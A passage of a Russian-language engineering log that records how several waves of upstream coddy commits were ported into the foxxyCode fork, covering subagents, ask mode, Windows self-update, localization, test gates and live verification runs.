  В консоли браузера только 404 `/foxxycode/scheduler/jobs` — бинарь собран без тега
  `scheduler`.

**Не прогнано живьём:**

- Полный цикл `config_set → config_commit → config_rollback` на HTTP-поверхности:
  сценарию нужен сервер, держащий ключ провайдера, а запись ключа в файл в этой среде
  запрещена песочницей. Цикл покрыт `features/config_tools.feature` (9 сценариев) и
  юнит-тестами; e2e-скрипты `examples/*/**_e2e_config.py` добавлены и ждут стенда.
- `!!` в интерактивной консоли: нужен настоящий TTY. Покрыто сценарием
  `features/cli_tui.feature` и юнит-тестами `chat_test.go`.

**Замечено (не дефект порта):** консоль (`external/cli`) не подключает
`SetConfigReloader`, поэтому в ней из семейства самонастройки виден только `config_get` —
ровно как в upstream, где реладер тоже подключён лишь в ACP-, HTTP- и gateway-входах.

### Известные риски этой волны

- Тулы самонастройки дают агенту запись в собственный `config.yaml`. `accept_edits` их
  не автоодобряет, но включены они по умолчанию — проговорить в релиз-нотах.
- `agent.llm_retry_max: 0` сменил смысл с «дефолт» на «ретраи выключены».
- `tools.output_limits`, result eviction и прочие риски прошлых волн остаются открытыми.

---

## Волна `1a84b37 → 7123d25a` (теги `0.9.80`–`0.9.84`) — ГОТОВО

20 не-merge коммитов (2026-08-17…28), 120 файлов в upstream. Портирована пятью коммитами
на ветке `claude/port-coddy-project-changes-9071af`. Особенность волны: значительная её
часть пришла в upstream **из форка** (PR #110 hijera — Windows update helper; ветка
`claude/foxxy-agent-status-line`; вся волна русской локализации — upstream догонял форк),
поэтому 9 из 20 коммитов пропущены как уже покрытые.

### Коммит 1 — reasoning на оборванных стримах (upstream `282fa3eb`, наш `1c9f2b25`)

`internal/llm/openai_stream.go` форка был побайтово равен upstream-до-фикса — чистый
черри-пик. Стрим, оборванный после reasoning-дельт, но до текста ответа, теперь возвращает
частичный ответ с этим reasoning вместо потери всего, что колбэк уже видел.

### Коммит 2 — Windows self-update через helper (upstream `ade4ce11` + `aa3fa0b1`, наш `a4f99e48`)

Windows не может переименовать поверх выполняемого образа, поэтому `foxxycode update`
стейджит бинарь рядом с целью, копирует себя в `%TEMP%\foxxycode-update-helper-*.exe`
и выходит; helper ждёт родителя (PID + creation time против переиспользования PID),
делает бэкап, меняет с раздельными бюджетами ретраев (SHARING_VIOLATION 30 с /
ACCESS_DENIED 5 с + текст про элевацию), пробует `__restart-after-update --probe`
(даунгрейд на релиз до хендоффа стартует старый бинарь напрямую, helper подметается
следующим апдейтом) и откатывает бэкап при неудачном рестарте. Плюс `SHA256SUMS`-проверка
(`release-binaries.yaml` форка уже публикует ассет с foxxycode_*-стемами — `checksum.go`
лёг verbatim), Range-докачка в 3 попытки под потолком 256 MiB c отбором 206-в-неверном-
оффсете, прогресс-бар только на терминале, `update -no-restart` для скриптов.
`RunHelper` — первый оператор `main()`; CI-джоба test-windows гоняет `./internal/update/...`.

**Расхождения с upstream (осознанные):**
- Протокол хендоффа — только PID+creation-time+argv, именованных объектов нет; ребренд
  свёлся к `helperPrefix`, бэкап-префиксу, `restartCoddy → restartFoxxyCode` и ~15 строкам.
- **Форковый гард spawn-точек** (`TestEverySpawnSiteHidesItsConsoleWindow`) потребовал
  решения, которого у upstream нет: запуск helper-а и restart-probe идут через
  `platform.HideConsoleWindow` (no-op в консоли, без окна под desktop-шеллом), а
  `restartFoxxyCode` задокументирован как исключение — перезапущенный бинарь и есть то,
  что оператор должен увидеть.

### Коммит 3 — live status line (upstream `65bcba58`+`b1bddaf0`+`9ed28022`+`87e33d4d`, наш `957ef374`)

SPA-часть родилась в форке (ed3bdde2/47a6ce60) и уехала в upstream через ветку
`claude/foxxy-agent-status-line` — сюда вернулись только дельты:
`deriveLiveStatus` различает running/pending тулколы (каждый вызов анонсируется pending,
пока стримится ответ, исполняются они последовательно — in_progress бьёт более поздний
pending), маппинги `foxxycode_memory_*`/`config_*` (+пара ключей `status.config`).
Консольная часть — новая: `external/cli/status.go` — Go-близнец `liveStatus.ts`
(глагол+цель+счётчик у спиннера, эскалация ожидания 15 с/60 с, без счётчика под
permission/question-модалкой, рестарт счётчика после одобрения; `blockStatus`/`unblockStatus`
из b1bddaf0 включены как финальное состояние). Интеграция в `app.go`/`tui/loader.go`
(`SetMessageFunc` на 80-мс тике)/`updates.go` легла на якоря без адаптации.

**Расхождение:** таблица фраз CLI **расширена** относительно upstream форковыми тулами —
`svn_*` (Working with SVN), `docs_edit`/`docs_write`, `foxxycode_browser_*` (Using the
browser) — зеркально SPA-таблице; CLI остаётся англоязычным. ⚠️ `external/cli` за
build-тегом `cli`: дефолтные гейты его не компилируют, тесты/линт только с `-tags=cli`.

### Коммит 4 — диски в workspace folder picker (upstream `e6543a75` + `c4f3aeee`, наш `9200531c`)

Пикер «Открыть папку» не мог покинуть диск: сервер отдавал `parent == path` для корня
диска (ряд `..` прятался), а `pathParent` в SPA резал только по `/` и схлопывал
`H:\…` в `/`. Теперь: `internal/platform.Drives()` (GetLogicalDrives-битмаска — без
per-letter stat-пробы, будящей съёмные носители), `?path=:drives:` — синтетический
уровень томов (`drives:true`, `parent == path`), корень тома отвечает `parent :drives:`;
листер — шов на `Server`, поэтому поведение тестируется на любой ОС. SPA: сепаратор-
агностичный `pathParent`, `cleanPathInput` (кавычки из «Копировать как путь»),
редактируемое поле пути (Enter — переход, кнопка `Go`/`Открыть` по состоянию),
глифы дисков, задизейбленный Open на уровне томов, sequence-токен `browseRequest`
против поздних устаревших листингов (c4f3aeee).

**Расхождения с upstream (осознанные):**
- `openapi.go` взят вместе с upstream-фиксом вложенности: 400/404/500 `errorResponseRef`
  вынесены из подкарты `"200"`, где лежали и в форке.
- 5 новых пар ключей `composer.folderModal.*` (en+ru); upstream-тест
  `localizes workspace controls in Russian` **выброшен** — он ассертит переводы их
  i18n-волны («отсоединённая» и перевод-калька слова `worktree`), расходящиеся
  с осознанными форковыми (`detached` как git-термин не переводится); RU-покрытие
  тех же поверхностей у форка уже есть своими тестами.
- CSS переписан на `--foxxycode-*`-токены; `npm run check:compat` и `test:layout` зелёные.
- Скриншоты upstream PR#127 (`ed2841a2`) **не** портированы — политика форка: снимать свои.

### Коммит 5 — CLDR-плюрализация + два фикса локализации (upstream `bb026113` + куски `98e106da`/`5083ac6f`, наш `98c72c89`)

Единственно новое из i18n-волны upstream: `translatePlural`/`tp` на `Intl.PluralRules`
(запись на CLDR-категорию под `key.category`, `{count}` автомёржится, фолбэк
категория → other → английский → ключ), `tp` в `useT()`. `messagesParity.test.ts`
заменён family-aware версией (семьи из дефолт-локали, каждая локаль несёт ровно
категории своих правил, token-parity ходит по ключам самой локали). Мигрированы
`tasks.chip.running/.total` и `prompts.permissionMeta.chars/.lines` — настоящие русские
формы вместо «двоеточных» обходов. Плюс два живых дефекта форка: cron-описания в русском
UI молча рендерились по-английски (не был зарегистрирован `cronstrue/locales/ru`;
добавлен + `cronLocale()`), и статуслесс-ошибка сохранения плана рендерила
«ошибка сохранения ()» (токен-фри ключ `prompts.planSaveFailedNoStatus`).

**Расхождение (форк чинит то, что upstream не дочинил):** cronstrue кидает **голые
строки**, а не Error-ы, поэтому upstream-ветка `e instanceof Error` их сообщения на
самом деле не сохраняла. Форк обрабатывает string-throw и срезает префикс `Error: `;
закреплено тестом «keeps cronstrue's field-naming message».

### Пропущено (9 коммитов)

- `4e899288`, `e22f6eb0`, `0bc4a56f`, `ba38ee10`, `f640362b`, `5083ac6f` (кроме
  cron-фикса выше) — волна русской локализации upstream: форк локализован **первым**,
  все поверхности уже под `t()` со своими неймспейсами ключей; порт создал бы
  параллельный словарь тех же строк.
- `2ec7bedb` (`settings/schemaI18n.ts`) — дублирующий механизм локализации схемы
  настроек. Форковый `schemaStrings.ts`+`schema.ru.ts` сильнее: ключи по точному
  английскому тексту без пропов через все уровни формы, перевод enum-лейблов (у upstream
  его нет вовсе) и coverage-гарантия `schemaStrings.test.ts` по фикстуре `ui-schema.json`
  (у upstream пропуск молча падает в английский). Не портируем.
- `d1b4dc45` — правит фразу о «постепенной локализации» в AGENTS/DESIGN/docs, которой
  в форковых доках никогда не было (переписаны с нуля под config-backed `ui.locale`).
- `ed2841a2` — 7 PNG скриншотов PR#127; снимем свои (follow-up ниже).

---

## Волна `7123d25a → 2c0872c4` (теги `0.9.85`–`1.0.1`) — ГОТОВО

51 не-merge коммит (2026-08-29…09-04), 329 файлов, +24k строк в upstream. Портирована
шестнадцатью коммитами на ветке `claude/coddy-project-upstream-sync-3c908a`. Крупнейший
блок волны — **субагенты** (`spawn_agent`, детские сессии `sub_…`, доверие к проектным
определениям, CLI/HTTP/SPA-поверхности), портирован как **итоговое состояние**
`git diff 7123d25a upstream/main`, а не по коммитам: upstream довёл фичу до ума пятью
review-раундами, и промежуточные состояния собирать не имело смысла. Второй по значимости
блок — **ask-режим**: upstream взял его из форка (`0145bf76 … ported from foxxy-agent`),
но упростил и ужесточил; по решению пользователя форк принял upstream-вариант целиком
(см. отдельный подраздел ниже).

### Коммит 1 — ACP: ответ на permission в обеих формах (upstream `106e4d9d`, наш `ee5dad8e`)

`PermissionResult.UnmarshalJSON` принимает и плоский, и вложенный `outcome`;
`permission.Approved(*acp.PermissionResult)` — единая проверка вместо сравнения строк в
`react.go` / `resume_permission.go`. Спека `features/acp_permission_answers.feature`.
README-ханк upstream пропущен (описывает coddy-специфичный раздел).

### Коммит 2 — CLI: reloader конфига и починка e2e-стенда (upstream `aee29651`, `e5f82782`, `a4f1f427`, `fda50894`, `71ef4dab`, наш `9bb1ddf8`)

`App.cfgAt atomic.Pointer` + `replaceConfig`, `newTurnAgent` с `SetConfigReloader`;
консоль дренирует turn-воркер перед обходом бандла сессии. Скрипты `examples/cli/*` взяты
в финальном виде; `examples/config.demo.yaml` → `rpa/qwen3.6-35b-a3b`. В стаб-конфигах
консольных тестов пришлось выключить форковую автогенерацию заголовка (`title.enable:
false`) — она съедала шаги scripted-провайдера.

### Коммит 3 — ask-режим: набор инструментов «как в coddy» (upstream `0145bf76` + куски `79070b0c`, наш `c26c706f`)

`askToolNames` = `read, keep_result, glob, grep, print_tree, websearch, webfetch,
question, load_skill`; `ToolSetForMode(mode, noSelfRun)` без вариадика basic/extended;
`toolCallRefusedByMode(mode, name, noSelfRun) (string, bool)` — один отказ на исполнении
для ask и для plan под `plan_no_self_run`; `ModeAllowsMCPTools` → false для `docs` и
`ask`. Удалены `tools.ask_disable_extended_tools`, `internal/tools/shell/readonly.go`
(валидатор read-only shell) и `internal/config/ask_tools_test.go`. Добавлен ключ
`prompts.ask_prompt` (`Prompts.AskFile()`), пропущенный через `internal/prompts/loader.go`
как override-файл. Текст `sections/ask/*` синхронизирован с upstream `ask.md`.

### Коммит 4 — ask-режим: закрытые обходы (upstream `79070b0c`, `efb39e06`, `efcd70e3`, наш `67c3f085`)

`runPlanSlug`/mention-slug из metadata и PATCH `runPlan` в ask → 409 **до** взятия
turn-лока и SSE-заголовков (`runPlanRefusedInAskMode`); `RunPlan` fail-closed; memory
copilot в ask получает `RecallTools` (`ReadOnly` в `RunBeforeTurnOptions`, снимок режима
в `memory_hooks`); `RecordAllowAlways` только после проверки отказа по режиму;
`finishToolCall` — общий хвост записи результата и для отказов; `session.IsValidMode`
вместо литералов в remote/cli/http/scheduler/telegram; remote-клиент декодирует
`errorEnvelope` вместо «любой 409 = busy».

### Коммит 5 — ask-режим: SPA, BDD/e2e, доки (upstream `28e857dd`, `dec40330`, наш `92b6e001`)

Гейт `@path`-вложений через `PROFILE_MODES`; `SchedulerJobEditorSheet` знает все пять
режимов (`JOB_MODES`, `normalizeJobMode`, ключи `scheduler.mode.docs/ask/debug`);
`features/ask_mode_http.feature` + `bdd_ask_mode_e2e_test.go` на реальном раннере со
стаб-бэкендом; живые `*_e2e_ask_mode.py` + `shared/ask_e2e_common.py`.

### Коммит 6 — NeuralDeep: выбор эндпоинта (upstream `42cdd6ec`, `2c71fdf5`, `4e8406c1`, `70021548`, `39ca42a6`, наш `39bd358f`)

`api.neuraldeep.ru` (Россия) / `api.neuraldeep.tech` (зеркало): селект
`data-testid="neuraldeep-api-base"`, хаб входа следует выбору
(`neuralDeepHubFor`), предупреждение о рассинхроне (`hubMismatch`), 409 на
перекрытый device-start. Go-файлы почти не расходились с базой — чистый мёрж.

### Коммит 7 — reasoning levels fetch (upstream `b5fa124e`, `860dc1a5`, `7cb91d2a`, `bb9027e1`, `92f04937`, `ffe088c4`, `26f111d7`, `6ee33470`, наш `fe547837`)

Кнопка «Получить уровни ризонинга» в карточке модели: `GET`-роут
`reasoning_levels_http.go`, `ReasoningLevelsField` + `useReasoningLevels`; `nil` и пустой
`reasoning_levels` различаются при сохранении (`cloneStringsPtr`); ручная правка
отменяет незавершённый fetch. Восемь upstream-коммитов сквошены в один порт с финальными
формулировками. Форковый `ModelField` сидит `multimodal:false` — тест ожидает это поле.

### Коммит 8 — превью todo-тулов и карточка plan-exit (upstream `6458e3df`, `da5c08e5`, наш `a699934b`)

`todoPlanSnapshotAfterToolCall` в `finishToolCall` кладёт снимок плана в `_meta`
(ключ ребрендирован `"coddy"` → `"foxxycode"` согласованно в Go и TS);
`chat/todoToolPreview.ts`; статусы и (после follow-up `01611ac8`) заголовок/счётчики
локализованы (`todoPreview.*`, `planExit.preview.*`).

### Коммит 9 — SwitchField (upstream `439f1776`, наш `23c0313d`)

Общий `settings/SwitchField.tsx` для булевых полей `SchemaForm`/`SkillsSection`.
Upstream-CSS использовал `:has()`, недоступный в Chromium 104 (JCEF) — заменён
маркер-классом `settings-switch-field--disabled`, гейт `check:compat` зелёный.

### Коммит 10 — производительность транскрипта (upstream `05318397`, `ae68b261`, `2fccc112`, наш `5e48672c`)

`ShadowTranscriptCache` с вытеснением устаревших сессий, `useStableHandler`, мемоизация
семи строк сообщений, CSS-containment строк. `App.tsx` (5k строк с форковыми
поверхностями) правился по смыслу, не патчем. `layout_browser_test.go` теперь мерит
content-box строк (containment добавил 4px паддинга).

### Коммит 11 — субагенты: конфиг, пакет, tooling, bgtask (upstream `530f049a`, наш `c15f45a5`)

`internal/subagents/*` verbatim (определения, loader со scope `builtin/user/project`,
trust receipts `<home>/subagents-trust.json`, `Limiter`, каталог); секция `subagents`
после `tools`; `Env.SpawnAgent`/`SubagentDepth`; `bgtask.KindAgent`, `Pool.Launch`,
`AgentInfo`. Сохранён форковый `resolveTimeoutSeconds` (`NoTimeout`, без множителя
`ExpectedSeconds`). `background_*` уведомления не шлются при `SubagentDepth > 0`.

### Коммит 12 — субагенты: сессии, runtime, промпты, тул (upstream `c2a1735c`, `2414d347`, `196a884b`…`494374c3`, наш `8b82b465`)

`internal/session/subagent.go` (`CreateSubagentSession`, `RunSubagentTurn`,
`DeleteSessionTree`, `ErrSubagentReadOnly`, `ErrReservedSessionID`), единый путь
допуска хода `beginTurn`/`admissible`/`BeginTurn` **вокруг** форковой последовательности
`markTurnActive` + Windows fail-fast лок + `awaitMCPReady`; дети получают клиентские
(ACP) MCP-декларации родителя (`RememberSessionMCPDeclaration`, `AddSessionMCPClient`).
`internal/agent/subagent.go` — spawn-хук, `applySubagentEnv`, CDATA-конверт отчёта;
отказы allowlist'а субагента идут через `finishToolCall` после `in_progress`.
Промпт-фрагменты `subagent_role.md`/`subagents.md` в манифестах `agent`, `plan`, `debug`.

### Коммит 13 — субагенты: HTTP, CLI, gateway, remote (upstream `89ab0bd3`, `dc77be11`, `d1ae1237`, `c5b6a161`, `d0b171ac`, наш `ae2938a5`)

`GET /foxxycode/subagents`, `POST …/{name}/trust|untrust`, `include_subagents` в списке
сессий, `readOnly`+`subagent` в messages, 409 на prompt/resume/branch/fork детей,
`ErrReservedSessionID` → 404, `DeleteSessionTree` при удалении сессии; `foxxycode agents
list|trust|untrust`; `status.spawnAgent` в консоли; `cancelWG`/`WaitCancels` в remote.
`openapi.go` в том же коммите; форковый PATCH-роут планов уже документировал
`runPlan` — 409 ask-режима дописан в него, а не вторым ключом.

### Коммит 14 — субагенты: SPA, доки, e2e (upstream `89ab0bd3`, `23d532fe`, код `e8466c86`, наш `3f58c3cd`)

`SubagentReadOnlyNotice` вместо композера в детском транскрипте, `subagentTranscript.ts`,
строка `agent <name>` с бейджем «Агент» и «Открыть транскрипт» в панели задач,
`docs/subagents.md`, `docs/plans/subagents.md`, e2e `*_e2e_subagents.py`,
`examples/agents_fixture/.foxxycode/agents/marker-reporter.md`.

### Follow-up после живого прогона (наши `ba5a9ba0`, `01611ac8`)

- `CreateSubagentSession` нормализовал режим switch'ем, знавшим только `plan`/`ask`, —
  ребёнок debug-родителя создавался в `agent`. Теперь `IsValidMode`; тесты на уровне
  сессии и через spawn-хук (`TestSpawnSubagentDebugParentForcesDebugMode`).
- Заголовок и счётчики todo-превью («Updated item», «N of M», «N completed», «N items»)
  были английскими литералами внутри чистого билдера — билдер отдаёт числа, строки
  собираются через `t()`/`tp()` (en+ru).

### Коммит 15 — стенды компакции для ACP и HTTP (upstream `eeb271d6`, `08afd3d4`, `5156d44a`)

`examples/acp/acp_e2e_compact.py` (ручной `/compact` + авто-порог через производный конфиг с
`max_context_tokens: 64`) и `examples/httpserver/http_e2e_compact.py` (`/compact` как промпт,
`POST /foxxycode/sessions/{id}/compact`, форсированная компакция одноходовой сессии:
`kept_messages: 0`) взяты в финальном виде после `5156d44a`; `cli_e2e_compact.py` в форке уже
был. Контракт форка совпадает: `CompactSession(…, force)` и строка `/compact` в транскрипте.
Проводка в `test_acp.sh`, `test_httpserver.sh`, `examples/README.md`. Живой прогон на
`neuraldeep`: HTTP — все четыре проверки; ACP — ручная фаза (11 строк, 1 summary) и авто-фаза
(7 строк, 1 summary). Ранее коммит числился в «Пропущено» — по просьбе пользователя портирован.

### Follow-up после установки в PhpStorm 2022.3 (JCEF Chromium 104)

Открытие старого диалога в панели IDE показывало оверлей «FoxxyCode UI error —
ResizeObserver loop limit exceeded». Два источника: (1) `content-visibility: auto` +
`contain-intrinsic-size` на строках транскрипта из блока G — Chromium 104 переключает
строку между плейсхолдером и реальным боксом внутри своего же цикла наблюдений
(в современном Chrome не воспроизводится); (2) наблюдатель `ChatScreen` за высотой
композера писал `--chat-composer-reserve` из колбэка. Решение: для `html[data-embed=
"intellij"]` containment строк выключен (**осознанное расхождение с upstream**, у которого
нет JCEF-хоста), запись резерва отложена в `requestAnimationFrame`, оверлеи IntelliJ/VS Code
игнорируют уведомления `ResizeObserver loop…`. Спека `features/ide_panel_resize_loop.feature`
(headless Chrome, `npm run test:panel`), uiTest в стенде IDE на Chromium 104, юнит в
`ChatScreen.test.tsx` и `transcriptRowContainmentCss.test.ts`. Попутно починен EDT-баг
`FoxxyCodeEditorContextService` (PR #54, тег 0.2.46): снимок редактора на пуле потоков.

### Ask-режим: что изменилось для пользователей форка

Форк был источником ask-режима, upstream его **сузил**. После этой волны:

- в ask **нет** `run_command` (даже read-only команд), MCP-тулов (в том числе с
  `readOnlyHint`), scheduler- и svn-чтения, `background_*`, `config_get`; остаются ровно
  девять инструментов: `read`, `keep_result`, `glob`, `grep`, `print_tree`, `websearch`,
  `webfetch`, `question`, `load_skill` (последний — только при `skills.auto_discovery`);
- всё вне списка отбивается на исполнении текстом «tool %q is not available in Ask mode
  because it is not read-only», без permission-промпта, — в том числе воспроизведённые из
  истории вызовы;
- **breaking:** ключ `tools.ask_disable_extended_tools` удалён. YAML с этим ключом
  по-прежнему загружается (неизвестные ключи игнорируются), но деления basic/extended
  больше нет — проговорить в релиз-нотах;
- новый ключ `prompts.ask_prompt` — путь к файлу-переопределению промпта ask;
- `runPlanSlug` в metadata и PATCH `runPlan` в ask → 409; memory copilot в ask только
  читает (`RecallTools`).

### Расхождения с upstream (осознанные)

- **Пять режимов вместо трёх.** Матрица спавна: `agent` → режим ребёнка по определению
  (`mode:` в frontmatter, иначе `agent`); `plan` и `debug` → ребёнок принудительно в
  режиме родителя; `ask` и `docs` → `spawn_agent` не предлагается и отказывается
  (`modeMaySpawn`). `definition.go` принимает `mode: debug`.
- **Промпты.** У форка нет плоских `agent.md`/`plan.md` — `{{.Subagents}}` и
  `{{.SubagentRole}}` живут во фрагментах `sections/{agent,plan,debug}/`; ask-промпт
  остаётся в `sections/ask/` с per-provider вариантами (текст синхронизирован с upstream
  `ask.md`, `prompts.ask_prompt` — override-файл поверх).
- `toolCallRefusedByMode` несёт форковый третий аргумент `noSelfRun` (plan-фича
  `plan_no_self_run`).
- Форковый `resolveTimeoutSeconds` в `bgtask` сохранён; `NoTimeout` не переопределяется.
- MCP-коннект детей асинхронный (форковый `connectConfiguredMCPServers`), ход ребёнка
  гейтит `awaitMCPReady`; `context.WithTimeout` только на клиентских декларациях.
- Guard зарезервированного префикса `sub_` стоит в create-пути `loadOrCreateSession`, а
  не в `EnsureHTTPSession` (иначе существующие дети не отдавались по HTTP).
- Windows fail-fast turn-лок + `runWakeTurn`-ретрай уже были в форке; 409 read-only
  ребёнка **не** ретраится (`isSubagentReadOnly` различается от busy).
- Автогенерация заголовка выключена в стаб-стендах (`title.enable: false`).
- `:has()` → маркер-класс; layout-тест мерит content-box.
- i18n сразу en+ru, все новые TSX через `t()`/`tp()`; `schema.ru.ts` дополнен блоком
  `subagents` и строками endpoint-пикера/ask_prompt.
- README-ханк `106e4d9d` и все PNG upstream не копируются — сняты свои (ниже).

### Пропущено

- `1246ee19`, `c9633eae`, `2ca7bdaf`, `7ff39c91`, `33a7d704`, `0a954c12`, `d370ef2d`,
  PNG-часть `e8466c86` — скриншоты upstream (политика форка: свои снимки).
- `internal/prompts/ask.md` — форк рендерит ask из `sections/ask/`.
- Ханки «проведения режима через поверхности», где форк уже имел ask (CLI `/mode`,
  Telegram, `/v1/models`, композер-пилюля) — сверены, различий по смыслу нет.

### Гейты

`go test` по всем тег-сетам (default, `http`, `memory`, `scheduler`, `cli`, `gateway`,
`http,scheduler,memory`), `make lint`, `make check-windows`, `make lint-windows`,
vitest 1195, `check:compat`, `test:layout`, `make build TAGS="http ui cli memory"`.
Единичный флак `internal/agent` при параллельном прогоне с `internal/session` — три
повторных прогона зелёные (известная особенность машины).

### Живой прогон (реальный провайдер `neuraldeep`, `qwen3.6-35b-a3b`)

Изолированные `FOXXYCODE_HOME`/config вне репо, ключ только через `NEURALDEEP_API_KEY`,
рабочая папка с `.foxxycode/agents/marker-reporter.md`:

- каталог субагентов → `needs_approval` для проектного `marker-reporter`; спавн отказан
  с подсказкой; `POST …/trust` → foreground-спавн, CDATA-отчёт в транскрипте родителя;
- `background: true` → строка `agent general` в панели задач, `background_wait` отдаёт
  отчёт; `include_subagents` показывает ребёнка; `POST` prompt в `sub_…` → 409;
- plan-родитель → ребёнок «## Mode: Plan»; debug-родитель → ребёнок `mode: debug`
  (после фикса `ba5a9ba0`); docs — `spawn_agent` нет в определениях;
- ask: ровно 9 инструментов на проводе; `runPlanSlug` → 409;
- `DELETE` родителя → ребёнок 404;
- Settings: fetch reasoning вернул `low/medium/high`; endpoint-пикер; SwitchField в
  Tools/Skills/Models; todo-превью в транскрипте.

Скриншоты сняты headless-Chrome с живой сборки (тёмная тема + светлая для
поверхностей с новыми цветами): панель задач со строкой агента и детальная карточка,
read-only детский транскрипт, Settings → Субагенты, endpoint-пикер, reasoning fetch
до/после, SwitchField в Навыках/Инструментах, todo-превью. Панель браузера Claude
композитит — долг прошлых волн по скриншотам этой волны не касается.

---

## Волна `2c0872c4 → b1605996` (теги `1.0.2`–`1.0.29`) — ГОТОВО

**131 не-merge коммит** (2026-09-04…09-10), **682 файла, +66 192 / −3 247 строк** — вдвое
больше предыдущего рекорда волны (`7123d25a → 2c0872c4`: 51 коммит / 329 файлов).
Портирована **шестью PR** на стеке веток: каждый следующий базируется на предыдущем,
чтобы ревью видело только свой верхний коммит, плюс седьмой с бумагами.
Все семь смерджены 2026-09-11…11-12; каждый мердж сразу тегируется и публикуется.

| PR | Ветка | Блок | Мердж | Тег |
| --- | --- | --- | --- | --- |
| [#70](https://github.com/hijera/foxxy-agent/pull/70) | `claude/port-coddy-agent-changes-36a716` | упоминания с диапазоном строк, хуки, `${CWD}`, `.agents/rules`, карточки `spawn_agent` | `45aac4d9` | `0.2.66` |
| [#71](https://github.com/hijera/foxxy-agent/pull/71) | `claude/upstream-wave-export-syntax` | объединение экспорта, подсветка синтаксиса, «Новая папка» в пикере | `f1e0a13b` | `0.2.67` |
| [#72](https://github.com/hijera/foxxy-agent/pull/72) | `claude/upstream-wave-usage-limits` | лимиты аккаунта NeuralDeep, ожидание сброса лимита | `0c9bef05` | `0.2.68` |
| [#74](https://github.com/hijera/foxxy-agent/pull/74) | `claude/upstream-wave-swarm` | `serve`, рой (swarm), уровни логов по компонентам | `b58ae156` | `0.2.69` |
| [#75](https://github.com/hijera/foxxy-agent/pull/75) | `claude/upstream-wave-packaging` | deb/rpm/Homebrew, `providers login codex` | `5f50cce1` | `0.2.70` |
| [#77](https://github.com/hijera/foxxy-agent/pull/77) | `claude/upstream-wave-misc` | device flow, комментарии в `config.yaml`, broadcast перезагрузки, Docker, русская терминология | `c65fa688` | `0.2.71` |
| [#78](https://github.com/hijera/foxxy-agent/pull/78) | `claude/changelog-backfill` | заметки для пяти релизов, вышедших без них (`0.2.55`–`0.2.62`) | `e9b29207` | `0.2.72` |

### Решения по волне

| Вопрос | Решение |
| --- | --- |
| Объём | Портируем всё, включая swarm, hooks и serve |
| Экспорт сессии | У форка **уже был** свой экспорт (20 файлов `session_export_*.go`), у upstream — слэш-команда с теми же именами файлов. Сведены в один движок `internal/export`; шесть форматов на обеих поверхностях; дефолты разные (UI — только диалог, `/export` — с инструментами) |
| `foxxycode codex` | Upstream команду удалил; здесь осталась псевдонимом с предупреждением |
| Ключи-переключатели | Upstream переименовал `cors.enabled` → `enable` и завёл новые как `enable`. Форк держался за `enabled` до 0.3.x, теперь тоже пишет `enable` — в YAML, в схеме, в форме настроек и в JSON API, так что конфиг переносится между агентами без правок. Старое написание `enabled` читается как алиас (`internal/config/switch_alias.go`): `-t` предупреждает, схема помечает ключ `deprecated`, ближайшая запись переименовывает его |
| Адрес по умолчанию | `foxxycode http` остаётся на `0.0.0.0`; узкий loopback-фоллбек (`ServeListenHost`) — только для `foxxycode serve`, где один процесс поднимает все подсистемы |
| `wait_for_limit_reset` | Как в upstream: выключено по умолчанию. Взаимодействие с форковым `llm_stall_retry` описано в `docs/config-reference.md` |
| `$id` JSON-схемы | GitHub Pages форка, включён из `main:/docs`. `docs/config.schema.json` **и есть** публикуемый файл — копии нет, поэтому upstream-скрипт `sync-site-schema.sh` не портирован |
| Packaging | Файлы `packaging/` под foxxyCode + deb/rpm в релизе; Homebrew — только шаблоны, без tap; homebrew/core-сабмишена нет (порог notability не близко) |
| Русская терминология | «навык» → «скил», названия тем английские, режим «Вопросы» → «Чат» — **на всех ключах форка**, не только на тронутых upstream. Грамматическая ошибка upstream «Автообнаружение скилы» исправлена на «скилов» |
| Образ Docker | Собирается со всеми поверхностями, `CMD` стал `serve -H 0.0.0.0 -P 12345` — поведенческое изменение для тех, кто запускает образ без override |

### Чем этот порт отличался от предыдущих

**Upstream взял у форка фичу.** Блок упоминаний с диапазоном строк помечен у upstream как
`Ported from hijera/foxxy-agent#54 minus its IDE half`, поэтому PR 1 оставил форковые
терминальную и paste-половины и взял только доработки upstream.

**Swarm и serve оказались сцеплены.** CLI-вход роя upstream свернул внутрь `serve`, а
`serve_gateway.go` требует per-component логгер из «прочего» коммита `641c8a72`, поэтому
три блока приехали одним PR вместо трёх.

**Форковые фичи вмешивались в портируемые тесты.** Автогенерация заголовка тратит лишний
сценарный ответ модели, а `llm_stall_retry` переотправляет вызов, не давший вывода, —
вместе они съедали исчерпанный 429 в фикстуре ожидания лимита. Оба выключены в
затронутых фикстурах, взаимодействие задокументировано.

**Живой прогон нашёл то, чего не нашли тесты.** Кольцо из реле и двух узлов на loopback выявило три бага, каждый невидимый для юнит-тестов: `serve --daemon` сообщал об ошибке при успешном старте (на Windows `ProcessAlive` одалживал строгую проверку личности у `ProcessGroupAlive`), реле вечно висело под красным баннером «окружение недоступно» (форковый health-пробник спрашивает `/v1/models`, которого у реле нет), и три `ConfigKey` называли несуществующие ключи. Ни один не ловится без запуска.

**Ребрендинг сломал вход в NeuralDeep, и ни один тест этого не видел.**
`NeuralDeepClientID` — это идентификатор в списке разрешённых клиентов на стороне хаба,
а не наша строка, — но однажды попал под замену `coddy → foxxycode`. Браузерный
поток это терпел (там значение лишь подписывает ключ), а device flow — то, через что
**всегда входила панель** и что эта волна сделала умолчанием в терминале, — отвечал
`HTTP 400: {"detail":"unknown client"}`. Спрошенный напрямую хаб выдаёт код устройства
для `coddy` и отказывает `foxxycode`. Тесты молчали, потому что закрепляли
ошибочный литерал: их писали после ребренда. Фикс в #77; само значение теперь
прибито отдельным тестом, а имя ключа в аккаунте осталось нашим через
`NeuralDeepKeyLabel`. **Вывод для будущих волн: значения протокола, которые проверяет
чужой сервер, ребрендить нельзя** — это исключение к карте переименований.

**Браузерные тесты никогда не гонялись в CI — и сразу нашли дефект.**
Ни один набор тегов в `make test` не нёс `http`, `ui` и `browser` одновременно,
поэтому пять тестов за `//go:build http && ui && browser` запускались только на машине
разработчика. #74 добавил строку с полным набором и впервые их включил.
Вскрылось три вещи, невидимые на Windows: на раннере Chrome не стартует без
`--no-sandbox` (AppArmor запрещает непривилегированные user namespaces); 20 секунд
chromedp на DevTools-сокет там не хватает; а сценарий панели исходил из того, что
черновик растит композер — чего он не делает нигде (поле зажато между 76px
и 180px и прокручивается внутри). Под этим лежал **настоящий дефект SPA**: запас
места под композером шёл через состояние React, так что момент записи в DOM
выбирал планировщик React, а не наш `requestAnimationFrame`, и коммит мог лечь
после рассылки наблюдений того же кадра — ровно то, на что Chromium 104 в JCEF
